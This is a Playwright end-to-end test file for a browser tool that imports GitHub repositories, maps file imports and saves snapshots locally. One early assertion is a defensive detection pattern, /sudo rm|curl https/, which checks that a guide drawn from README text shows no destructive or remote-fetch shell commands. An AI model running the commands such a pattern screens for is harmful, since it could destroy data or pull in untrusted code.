    await page.getByRole('link', { name: 'Learn this repository' }).click()
    const guide = page.getByRole('region', { name: 'Getting Started' })
    await expect(guide.getByText('Choose a dedicated environment. Read your team setup notes first.')).toBeVisible()
    await expect(guide.getByRole('link', { name: 'README.md:3–4' })).toHaveAttribute('href', 'https://github.com/example/python-project/blob/' + sha + '/README.md#L3-L4')
    await expect(guide.getByRole('link', { name: 'README.md:7–8' })).toBeVisible()
    await expect(guide.getByRole('link', { name: '.github/CONTRIBUTING.md:2' })).toBeVisible()
    await expect(guide.getByText(/Additional instructions may be in files or links outside/)).toBeVisible()
    await expect(guide.getByText(/sudo rm|curl https/)).toHaveCount(0)
    await expect(guide.locator('img,script,a[href*="example.invalid"]')).toHaveCount(0)
    expect(requests).toEqual([])
    await page.reload()
    await expect(guide.getByText('Explain the change and include a test case.')).toBeVisible()
  })

  test('follows a saved Python import through folders, evidence and related files on mobile', async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    const explorer = page.getByRole('region', { name: 'Repository structure' })
    await explorer.getByRole('link', { name: 'pkg/', exact: true }).focus()
    await page.keyboard.press('Enter')
    await expect(explorer.getByRole('heading', { name: 'pkg', exact: true })).toBeFocused()
    await expect(explorer).toContainText('saved files')
    await expect(explorer.getByText('No matching folder description in the saved README.')).toBeVisible()
    await explorer.getByRole('link', { name: 'main.py', exact: true }).focus()
    await page.keyboard.press('Enter')
    const connections = page.getByRole('region', { name: 'How files connect' })
    await expect(connections.getByRole('heading', { name: 'How files connect', exact: true })).toBeFocused()
    const selected = page.url()
    await expect(connections.getByText('This file imports', { exact: false })).toBeVisible()
    await expect(connections.getByRole('link', { name: 'pkg/tools.py', exact: true })).toBeVisible()
    await connections.getByRole('link', { name: 'Read the import statement pkg/main.py:1', exact: true }).click()
    await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('from . import tools')
    await page.goBack()
    await expect(page).toHaveURL(selected)
    await page.goForward()
    await page.getByRole('link', { name: 'Back to file connections in Learn' }).click()
    await page.reload()
    await expect(page).toHaveURL(selected)
    await connections.getByRole('link', { name: 'pkg/tools.py', exact: true }).click()
    await expect(connections.getByText(/This file is imported by/).first()).toBeVisible()
    await expect(connections.getByRole('link', { name: /parse_value.*line/ })).toBeVisible()
    const incoming = connections.getByRole('link', { name: 'Read the import statement pkg/main.py:1', exact: true })
    await expect(incoming).toHaveAttribute('href', /path=pkg%2Fmain\.py&line=1.*learn-file=pkg%2Ftools\.py/)
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
    await connections.getByRole('link', { name: 'Explore this file in Analyse graph' }).click()
    await expect(page.getByRole('heading', { name: 'Dependency graph', exact: true })).toBeVisible()
    await expect(page.getByRole('navigation', { name: 'Repository modes' }).getByRole('link', { name: 'Analyse', exact: true }))
      .toHaveAttribute('aria-current', 'true')
    await page.getByRole('navigation', { name: 'Repository modes' }).getByRole('link', { name: 'Learn', exact: true }).click()
    await explorer.getByRole('link', { name: 'bad.py', exact: true }).click()
    await expect(connections.getByText(/could not establish a supported connection/)).toBeVisible()
  })

  test('keeps deep mixed-language folder views shallow and file lists bounded', async ({ page }) => {
    const folder = Array.from({ length: 100 }, () => 'a').join('/')
    const subset = Object.fromEntries<string>([
      ['index.ts', 'export const entry = 1;'],
      ...Array.from({ length: 10 }, (_, index) => [folder + '/file' + index + '.py', 'def saved(): pass\n'] as const),
    ])
    await page.route(base + '/git/trees/' + treeSha + '?recursive=1', route => route.fulfill({ json: {
      truncated: false, tree: [license, ...Object.entries(subset).map(([path, body]) => entry(path, body))],
    } }))
    for (const [path, body] of Object.entries(subset)) await page.route(raw + '/' + path, route => route.fulfill({ body }))
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    const explorer = page.getByRole('region', { name: 'Repository structure' })
    await expect(explorer.getByText('11 saved files · Python, TypeScript')).toBeVisible()
    await expect(explorer.getByRole('link', { name: 'a/', exact: true })).toHaveCount(1)
    const target = new URL(page.url())
    target.hash += '?' + new URLSearchParams({ folder })
    await page.goto(target.href)
    await expect(explorer.getByRole('heading', { name: folder })).toBeVisible()
    await expect(explorer.getByRole('link', { name: /file\d\.py/ })).toHaveCount(8)
    await explorer.getByText('Show 2 more files').click()
    await expect(explorer.getByRole('link', { name: /file\d\.py/ })).toHaveCount(10)
  })

  test('isolates progress by commit and clears imported progress without clearing Tomli', async ({ page }) => {
    const roadmap = page.getByRole('region', { name: 'Learning roadmap' })
    const step = roadmap.getByRole('checkbox', { name: /saved folders and languages/ })
    await page.goto('./#/snapshots/' + bundle.snapshot.snapshot_id + '/learn')
    await step.click()
    await expect(step).toBeChecked()
    const saved = []
    for (const commit of [sha, revisions[0]]) {
      await page.goto('./#/import')
      await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
      await page.getByLabel('Branch, tag or commit (optional)').fill(commit)
      await page.getByRole('button', { name: 'Import and analyse' }).click()
      await page.getByRole('link', { name: 'Learn this repository' }).click()
      saved.push(page.url())
      await expect(step).not.toBeChecked()
      await step.click()
      await expect(step).toBeChecked()
    }
    expect(saved[0]).not.toBe(saved[1])
    await page.goto('./#/import')
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByLabel('Branch, tag or commit (optional)').fill(sha)
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    await expect(page).toHaveURL(saved[0])
    await expect(step).toBeChecked()
    await page.goto('./#/my-repositories')
    page.once('dialog', dialog => dialog.accept())
    await page.getByRole('button', { name: 'Clear browser storage' }).click()
    await expect(page.getByText('Browser library cleared.')).toBeVisible()
    await page.goto(saved[0])
    await expect(page.getByText(/This snapshot is not available in the demo/)).toBeVisible()
    await page.goto('./#/snapshots/' + bundle.snapshot.snapshot_id + '/learn')
    await expect(step).toBeChecked()
  })

  test('retains a malformed manifest without treating partial values as framework evidence', async ({ page }) => {
    const manifest = '{"dependencies":{"react":"^19"'
    await page.route(base + '/git/trees/' + treeSha + '?recursive=1', route => route.fulfill({ json: {
      truncated: false, tree: [...entries, entry('package.json', manifest)],
    } }))
    await page.route(raw + '/package.json', route => route.fulfill({ body: manifest }))
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    await expect(page.getByText('No supported framework or build-tool declarations were identified')).toBeVisible()
    await page.getByText('Read package.json', { exact: true }).click()
    await expect(page.locator('pre').filter({ hasText: 'react' })).toBeVisible()
  })

  for (const cancel of [false, true]) {
    test(cancel ? 'cancels while reading pinned documentation' : 'rejects documentation bytes from a different version', async ({ page }) => {
      await page.route(base + '/git/trees/' + treeSha + '?recursive=1', route => route.fulfill({ json: {
        truncated: false, tree: [...entries, entry('README.md', 'Original documentation')],
      } }))
      await page.route(raw + '/README.md', route => cancel ? undefined : route.fulfill({ body: 'Different document!!!' }))
      await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
      await page.getByRole('button', { name: 'Import and analyse' }).click()
      if (cancel) {
        await expect(page.getByText(/Reading pinned documentation/)).toBeVisible()
        await page.getByRole('button', { name: 'Cancel import' }).click()
      } else {
        await expect(page.getByText('Documentation did not match the pinned Git tree.')).toBeVisible()
      }
      await expect(page.getByText('No saved imports yet.')).toBeVisible()
    })
  }

  for (const [kind, detail] of [
    ['rate limit', 'GitHub rate limit'], ['network interruption', 'connection was interrupted'],
    ['HTTP error', 'GitHub could not load the requested documentation'],
  ] as const) {
    test('saves verified source after a documentation ' + kind, async ({ page }) => {
      const verified = 'This is a tool for demonstrating verified source.'
      await page.route(base + '/git/trees/' + treeSha + '?recursive=1', route => route.fulfill({ json: {
        truncated: false, tree: [...entries, entry('README.md', verified), entry('CONTRIBUTING.md', 'Contributing'), entry('package.json', '{}')],
      } }))
      await page.route(raw + '/README.md', route => route.fulfill({ body: verified }))
      await page.route(raw + '/CONTRIBUTING.md', route => kind === 'network interruption' ? route.abort('connectionreset')
        : route.fulfill({ status: kind === 'rate limit' ? 429 : 503 }))
      const laterRequests: string[] = []
      page.on('request', request => { if (request.url() === raw + '/package.json') laterRequests.push(request.url()) })
      await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
      await page.getByRole('button', { name: 'Import and analyse' }).click()
      await expect(page.getByRole('status').filter({ hasText: detail })).toBeVisible()
      await page.getByRole('link', { name: 'Learn this repository' }).click()
      await expect(page.getByText(detail, { exact: false })).toBeVisible()
      await expect(page.getByText('Not established from available documentation')).toHaveCount(0)
      await expect(page.getByText('Read README.md', { exact: true })).toHaveCount(0)
      expect(laterRequests).toEqual([])
      await page.reload()
      await expect(page.getByText(detail, { exact: false })).toBeVisible()
      await page.getByRole('link', { name: 'peer.py:2' }).click()
      await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('class Worker:')
    })
  }

  test('opens a pre-documentation saved snapshot with a safe re-import path', async ({ page }) => {
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    await page.evaluate(() => new Promise<void>((resolve, reject) => {
      const open = indexedDB.open('repobrain-browser')
      open.onerror = () => reject(open.error)
      open.onsuccess = () => {
        const db = open.result
        const transaction = db.transaction('snapshots', 'readwrite')
        transaction.oncomplete = () => { db.close(); resolve() }
        transaction.onabort = () => { db.close(); reject(transaction.error) }
        const cursor = transaction.objectStore('snapshots').openCursor()
        cursor.onsuccess = () => {
          const entry = cursor.result
          if (!entry) { transaction.abort(); return }
          const record = entry.value
          delete record.documentation
          entry.update(record)
        }
      }
    }))
    await page.reload()
    await expect(page.getByRole('link', { name: 'Import this repository again' })).toBeVisible()
    await expect(page.getByRole('region', { name: 'Getting Started' })).toContainText('evidence is unavailable')
    await page.getByRole('link', { name: 'peer.py:2' }).click()
    await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('class Worker:')
    await page.goBack()
    await page.getByRole('link', { name: 'Import this repository again' }).click()
    await expect(page.getByLabel('Public GitHub repository URL')).toHaveValue('https://github.com/example/python-project')
    await expect(page.getByLabel('Branch, tag or commit (optional)')).toHaveValue(sha)
  })

  for (const direction of ['incoming', 'outgoing'] as const) {
    test('opens the recommended file with an ' + direction + '-only connection', async ({ page }) => {
      const subset = {
        'pkg/__init__.py': '',
        'pkg/main.py': direction === 'outgoing' ? 'from . import tools\n' : 'def boot(): pass\n',
        'pkg/tools.py': 'def helper(): pass\n',
        'test_ref.py': 'import pkg.main\n',
      }
      if (direction === 'outgoing') subset['test_ref.py'] = ''
      await page.route(base + '/git/trees/' + treeSha + '?recursive=1', route =>
        route.fulfill({ json: { truncated: false, tree: [license, ...Object.entries(subset).map(([path, body]) => entry(path, body))] } }))
      for (const [path, body] of Object.entries(subset)) {
        await page.route(raw + '/' + path, route => route.fulfill({ body }))
      }
      await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
      await page.getByRole('button', { name: 'Import and analyse' }).click()
      const guide = page.getByRole('region', { name: 'Understand this repository' })
      await expect(guide.getByRole('link', { name: 'Start reading' })).toHaveAttribute('href', /path=pkg%2Fmain.py/)
      await guide.getByRole('link', { name: 'See connections' }).click()
      await expect(page.getByLabel('Direction')).toHaveValue(direction)
      const inspector = page.getByRole('region', { name: 'Selected node inspector' })
      await expect(inspector.getByRole('heading', { name: 'pkg.main', exact: true })).toBeVisible()
      const side = inspector.getByRole('heading', { name: direction === 'incoming' ? 'Incoming relationships' : 'Outgoing relationships' }).locator('..')
      await expect(side.getByRole('link', { name: direction === 'incoming' ? 'test_ref.py:1' : 'pkg/main.py:1' })).toBeVisible()
    })
  }

  test('explores worker analysis, diagnostics and stored snapshots on mobile', async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByText('How connections were found').click()
    await expect(page.getByText(/ambiguous · dupe/)).toBeVisible()
    await expect(page.getByText(/unresolved · missing/)).toBeVisible()
    await expect(page.getByText(/syntax · Syntax errors/)).toBeVisible()
    await expect(page.getByText(/unsupported · Symbol resolution.*peer\.helper/)).toBeVisible()
    await page.getByRole('link', { name: 'See connections' }).click()
    await page.getByLabel('Exact file path').fill('peer.py')
    await page.getByLabel('Node kind').selectOption('module')
    await page.getByRole('button', { name: 'Apply filters' }).click()
    await page.getByRole('button', { name: /peer.*peer\.py/ }).click()
    await page.getByText(/Text view/).click()
    const edges = page.locator('.text-graph .edge-list')
    await expect(edges.getByRole('listitem').filter({ hasText: /^peer\s*IMPORTS →\s*read$/ })).toHaveCount(1)
    await expect(edges.getByRole('listitem').filter({ hasText: /^read\s*IMPORTS →\s*peer$/ })).toHaveCount(2)
    await page.getByLabel('Node kind').selectOption('method')
    await page.getByRole('button', { name: 'Apply filters' }).click()
    await page.getByRole('button', { name: /Worker\.run.*peer\.py/ }).click()
    const inspector = page.getByRole('region', { name: 'Selected node inspector' })
    await expect(inspector).toContainText('peer.py:3')
    await expect(inspector).toContainText('async')
    await inspector.getByRole('link', { name: 'Open file' }).click()
    await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('@decorator')
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    await expect(page.getByRole('link', { name: /example\/python-project ·/ })).toBeVisible()
    await page.getByRole('button', { name: 'Re-import' }).click()
    await expect(page.getByLabel('Branch, tag or commit (optional)')).toHaveValue(sha)
    page.once('dialog', dialog => dialog.accept())
    await page.getByRole('button', { name: 'Delete example/python-project' }).click()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
    await page.reload()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
  })

  test('leaves the library intact when a replacement transaction aborts', async ({ page }) => {
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('heading', { name: 'Partial repository coverage' })).toBeVisible()
    const saved = page.url()
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    await page.evaluate(() => {
      const put = IDBObjectStore.prototype.put
      IDBObjectStore.prototype.put = function (...args: Parameters<typeof put>) {
        if (this.name === 'snapshots') {
          this.transaction.abort()
          return {} as IDBRequest
        }
        return put.apply(this, args)
      }
    })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('alert')).toContainText('storage transaction did not finish')
    await page.goto(saved)
    await expect(page.getByRole('heading', { name: 'Partial repository coverage' })).toBeVisible()
  })

  test('cancels analysis before publishing a snapshot', async ({ page }) => {
    await page.route(/tree-sitter-python.*\.wasm/, () => undefined)
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByText('Analysing definitions and imports')).toBeVisible()
    await page.getByRole('button', { name: 'Cancel import' }).click()
    await expect(page.getByRole('button', { name: 'Import and analyse' })).toBeEnabled()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
    await expect(page.getByRole('alert')).toHaveCount(0)
  })

  test('ignores corrupted records and keeps the Tomli fallback available', async ({ page }) => {
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('link', { name: 'Learn this repository' })).toBeVisible()
    const importedId = page.url().split('/').at(-2)!
    await page.evaluate(async ({ importedId, sampleId }) => {
      await new Promise<void>((resolve, reject) => {
        const request = indexedDB.open('repobrain-browser')
        request.onerror = () => reject(request.error)
        request.onsuccess = () => {
          const db = request.result
          const transaction = db.transaction('snapshots', 'readwrite')
          const store = transaction.objectStore('snapshots')
          store.put({ key: 'corrupted', files: {} })
          const saved = store.getAll()
          saved.onsuccess = () => {
            const imported = saved.result.find(record => record.snapshot?.snapshot_id === importedId)
            if (!imported) { transaction.abort(); return }
            store.put(JSON.parse(JSON.stringify(imported).replaceAll(importedId, sampleId)))
          }
          transaction.oncomplete = () => { db.close(); resolve() }
          transaction.onabort = () => { db.close(); reject(transaction.error) }
        }
      })
    }, { importedId, sampleId: bundle.snapshot.snapshot_id })
    await page.getByRole('link', { name: 'My repositories', exact: true }).click()
    await page.reload()
    await expect(page.getByText(/Some stored snapshots could not be reopened/)).toBeVisible()
    await expect(page.getByRole('link', { name: 'Open Tomli' })).toBeVisible()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
    page.once('dialog', dialog => dialog.accept())
    await page.getByRole('button', { name: 'Clear browser storage' }).click()
    await expect(page.getByText('Browser library cleared.')).toBeVisible()
    await expect(page.getByText(/Some stored snapshots could not be reopened/)).toHaveCount(0)
    await page.getByRole('link', { name: 'Open Tomli' }).click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    await expect(page.getByRole('heading', { name: 'Learn hukkin/tomli' })).toBeVisible()
  })

  test('resolves supported imports and omits ambiguous and unsupported targets', async ({ page }) => {
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'See connections' }).click()
    await page.getByLabel('Node kind').selectOption('module')
    await page.getByLabel('Exact file path').fill('import_cases.py')
    await page.getByRole('button', { name: 'Apply filters' }).click()
    await page.getByRole('button', { name: /import_cases.*import_cases\.py/ }).click()
    const outgoing = page.getByRole('heading', { name: 'Outgoing relationships' }).locator('..')
    await expect(outgoing.getByRole('button', { name: 'pkg.tools', exact: true })).toHaveCount(3)
    await expect(outgoing.getByRole('listitem')).toHaveCount(3)
    for (const line of [1, 2, 3]) await expect(outgoing.getByRole('link', { name: 'import_cases.py:' + line, exact: true })).toBeVisible()
    await outgoing.getByRole('link', { name: 'import_cases.py:2', exact: true }).click()
    await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('from pkg import tools')
  })

  test('enforces five snapshots but re-imports the same pinned commit at capacity', async ({ page }) => {
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    for (const revision of revisions.slice(0, 5)) {
      await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
      await page.getByLabel('Branch, tag or commit (optional)').fill(revision)
      await page.getByRole('button', { name: 'Import and analyse' }).click()
      await expect(page.getByRole('link', { name: 'See connections' })).toBeVisible()
      await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    }
    const library = page.getByRole('region', { name: 'Saved in this browser' })
    await expect(library.getByRole('button', { name: 'Re-import' })).toHaveCount(5)
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByLabel('Branch, tag or commit (optional)').fill(revisions[5])
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('alert')).toContainText('library is full')
    const first = library.getByRole('link', { name: 'example/python-project · ' + revisions[0].slice(0, 10) })
    const href = await first.getAttribute('href')
    await first.locator('..').getByRole('button', { name: 'Re-import' }).click()
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('link', { name: 'See connections' })).toBeVisible()
    expect(new URL(page.url()).hash).toBe(href)
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    await expect(library.getByRole('button', { name: 'Re-import' })).toHaveCount(5)
  })

  test('cancels after IndexedDB queues a write and rolls back publication', async ({ page }) => {
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('link', { name: 'See connections' })).toBeVisible()
    const previous = page.url()
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    await page.evaluate(() => {
      const put = IDBObjectStore.prototype.put
      IDBObjectStore.prototype.put = function (...args: Parameters<typeof put>) {
        const request = put.apply(this, args)
        if (this.name === 'snapshots') request.addEventListener('success', () => {
          const cancel = Array.from(document.querySelectorAll('button')).find(button => button.textContent === 'Cancel import')
          cancel?.click()
        }, { once: true })
        return request
      }
    })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByLabel('Branch, tag or commit (optional)').fill(revisions[0])
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('button', { name: 'Import and analyse' })).toBeEnabled()
    await expect(page.getByRole('alert')).toHaveCount(0)
    await page.reload()
    await expect(page.getByRole('button', { name: 'Re-import' })).toHaveCount(1)
    await page.goto(previous)
    await expect(page.getByRole('link', { name: 'See connections' })).toBeVisible()
  })

  test('asks for re-import when a stored analyzer version is stale', async ({ page }) => {
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('link', { name: 'See connections' })).toBeVisible()
    await page.evaluate(() => new Promise<void>((resolve, reject) => {
      const request = indexedDB.open('repobrain-browser')
      request.onerror = () => reject(request.error)
      request.onsuccess = () => {
        const db = request.result
        const transaction = db.transaction('snapshots', 'readwrite')
        const cursor = transaction.objectStore('snapshots').openCursor()
        cursor.onsuccess = () => {
          if (cursor.result) cursor.result.update({ ...cursor.result.value, analyzer: 'python-tree-sitter-v1' })
        }
        transaction.oncomplete = () => { db.close(); resolve() }
        transaction.onabort = () => { db.close(); reject(transaction.error) }
      }
    }))
    await page.reload()
    await expect(page.getByText(/If browser storage was cleared, import it again/)).toBeVisible()
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    await expect(page.getByText(/Some stored snapshots could not be reopened/)).toBeVisible()
  })

  test('rejects invalid input without contacting GitHub', async ({ page }) => {
    let requests = 0
    page.on('request', request => { if (request.url().startsWith('https://api.github.com/')) requests++ })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project/tree/main')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('alert')).toContainText('repository URL only')
    expect(requests).toBe(0)
  })

  for (const [label, path, reply, message] of [
    ['missing public repository', base, { status: 404 }, /could not find a public repository/],
    ['invalid ref', base + '/commits/main', { status: 422 }, /could not resolve that branch, tag, or commit/],
    ['missing ref', base + '/commits/main', { status: 404 }, /could not resolve that branch, tag, or commit/],
    ['missing license', base + '/license?ref=' + sha, { status: 404 }, /could not find a license at the selected commit/],
    ['unsupported license', base + '/license?ref=' + sha, { json: {
      path: license.path, sha: license.sha, encoding: 'base64', content: 'TUlU', license: { spdx_id: 'GPL-3.0' },
    } }, /license at this commit is not supported/],
    ['unclassified license', base + '/license?ref=' + sha, { json: {
      path: license.path, sha: license.sha, encoding: 'base64', content: 'TUlU', license: null,
    } }, /could not recognize the license at this commit/],
    ['unsupported source files', base + '/git/trees/' + treeSha + '?recursive=1', {
      json: { truncated: false, tree: [license, entry('questions.csv', 'title,question\n')] },
    }, /no supported source files/],
    ['redirect', base, { status: 302, headers: { location: 'https://example.org/' } }, /redirected/],
    ['quota exhaustion', base, { status: 403, headers: { 'x-ratelimit-remaining': '0', 'access-control-expose-headers': 'x-ratelimit-remaining' } }, /rate limit reached/],
    ['truncated tree', base + '/git/trees/' + treeSha + '?recursive=1', { json: { truncated: true, tree: [] } }, /incomplete or too large/],
  ] as const) {
    test('reports ' + label, async ({ page }) => {
      await page.route(path, route => route.fulfill(reply))
      await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
      await page.getByRole('button', { name: 'Import and analyse' }).click()
      await expect(page.getByRole('alert')).toContainText(message)
      await expect(page.getByText('No saved imports yet.')).toBeVisible()
    })
  }

  test('does not use a default-branch license from a different blob', async ({ page }) => {
    await page.route(base + '/license?ref=' + sha, route => route.fulfill({ json: {
      path: license.path, sha: license.sha, encoding: 'base64', content: 'TUlU', license: { spdx_id: 'NOASSERTION' },
    } }))
    await page.route(base + '/license', route => route.fulfill({ json: {
      path: license.path, sha: 'c'.repeat(40), license: { spdx_id: 'MIT' },
    } }))
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('alert')).toContainText('could not recognize the license')
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
  })

  test('rejects a source response larger than its byte budget', async ({ page }) => {
    await page.route(raw + '/read.py', route => route.fulfill({ body: 'x'.repeat(131073) }))
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('alert')).toContainText('exceeded the import limit')
  })

  test('reports a network failure', async ({ page }) => {
    await page.route(base, route => route.abort())
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('alert')).toContainText('could not be reached')
  })

  test('cancels an in-flight request and permits retry', async ({ page }) => {
    await page.route(base, () => undefined, { times: 1 })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('button', { name: 'Cancel import' }).click()
    await expect(page.getByRole('button', { name: 'Import and analyse' })).toBeEnabled()
    await expect(page.getByRole('alert')).toHaveCount(0)
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('heading', { name: 'Partial repository coverage' })).toBeVisible()
  })
})

test.describe('browser JavaScript and TypeScript analysis', () => {
  const sha = 'd'.repeat(40)
  const treeSha = 'c'.repeat(40)
  const base = 'https://api.github.com/repos/example/mixed-project'
  const raw = 'https://raw.githubusercontent.com/example/mixed-project/' + sha
  const files: Record<string, string> = {
    'LICENSE': 'MIT',
    'app.tsx': "import { Panel } from './ui/Panel';\r\nimport './boot.js';\r\nimport './lib';\r\nimport './ambiguous';\r\nimport './missing';\r\nimport 'react';\r\nimport './theme.css';\r\nimport('./later');\r\nrequire('./old');\r\nimport '../escape';\r\nimport type { Model } from './model';\r\nexport const App = () => <Panel />;\r\n",
    'boot.js': "export function boot() { return true; }\nimport './lib//index.ts';\nexport { Panel } from './ui/Panel.jsx';\n",
    'lib/index.ts': 'export class Library {\n  async run(): Promise<number> { return 42; }\n}\n',
    'broken.ts': 'function broken( \n',
    'ambiguous.js': 'export const item = 1;\n',
    'ambiguous.ts': 'export const item = 2;\n',
    'ambiguous/index.ts': 'export const item = 3;\n',
    'model.ts': "import { type Other } from './other';\nexport interface Model {}\nimport Alias = Namespace.Member;\n",
    'other.ts': 'export interface Other {}\n',
    'ui/Panel.jsx': 'export function Panel() {\n  return <button>Run</button>;\n}\n',
    'python.py': 'def keep_python():\n    return True\n',
    'java/Main.java': 'package app;\r\nimport lib.Helper;\r\nimport static lib.Helper.VALUE;\r\nclass Main {\r\n  Main() {}\r\n}\r\n',
    'java/unusual/Helper.java': 'package lib;\npublic record Helper(int value) {}\n',
    'native/main.c': '/* entry */\r\n#include "local.h"\r\nint run(void) { return counter(); }\r\n',
    'native/local.h': 'int counter(void);\n',
    'native/scope.cpp': 'namespace sample { class Box { public: void open() {} }; }\n',
  }
  const tree = Object.entries(files).map(([path, body]) => ({
    path, type: 'blob', mode: '100644', size: Buffer.byteLength(body),
    sha: createHash('sha1').update('blob ' + Buffer.byteLength(body) + '\0').update(body).digest('hex'),
  }))

  test.beforeEach(async ({ page }) => {
    await page.route('https://api.github.com/**', async route => {
      const url = route.request().url()
      if (url === base) await route.fulfill({ json: { private: false, full_name: 'example/mixed-project', default_branch: 'main' } })
      else if (url === base + '/commits/main') await route.fulfill({ json: { sha, commit: { tree: { sha: treeSha } } } })
      else if (url === base + '/git/trees/' + treeSha + '?recursive=1') await route.fulfill({ json: { truncated: false, tree } })
      else if (url === base + '/license?ref=' + sha) await route.fulfill({ json: {
        path: 'LICENSE', encoding: 'base64', content: 'TUlU', sha: tree[0].sha, license: { spdx_id: 'MIT' },
      } })
      else await route.abort()
    })
    await page.route(raw + '/**', async route => {
      const path = new URL(route.request().url()).pathname.split('/').slice(4).join('/')
      if (Object.hasOwn(files, path)) await route.fulfill({ body: files[path] })
      else await route.abort()
    })
    await page.goto('./')
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/mixed-project')
  })

  test('resolves mixed ES imports and preserves Python and exact TSX lines after refresh', async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 })
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'See connections' }).waitFor()
    await page.reload()
    await page.getByText('How connections were found').click()
    await page.getByText(/more diagnostic source lines/).click()
    await expect(page.getByText(/ambiguous.*matches ambiguous\.js, ambiguous\.ts/)).toBeVisible()
    await expect(page.getByText(/unresolved.*No matching file.*missing/)).toBeVisible()
    await expect(page.getByText(/external.*configured alias: react/)).toBeVisible()
    await expect(page.getByText(/unsupported.*Dynamic import or CommonJS require/)).toHaveCount(2)
    await expect(page.getByText(/unsupported.*leaves the repository/)).toBeVisible()
    await expect(page.getByText(/unsupported.*Type-only/)).toHaveCount(2)
    await expect(page.getByText(/ambiguous.*ambiguous\/index\.ts/)).toBeVisible()
    await expect(page.getByText(/unsupported.*Non-canonical relative import path/)).toBeVisible()
    await expect(page.getByText(/unsupported.*Re-export resolution/)).toBeVisible()
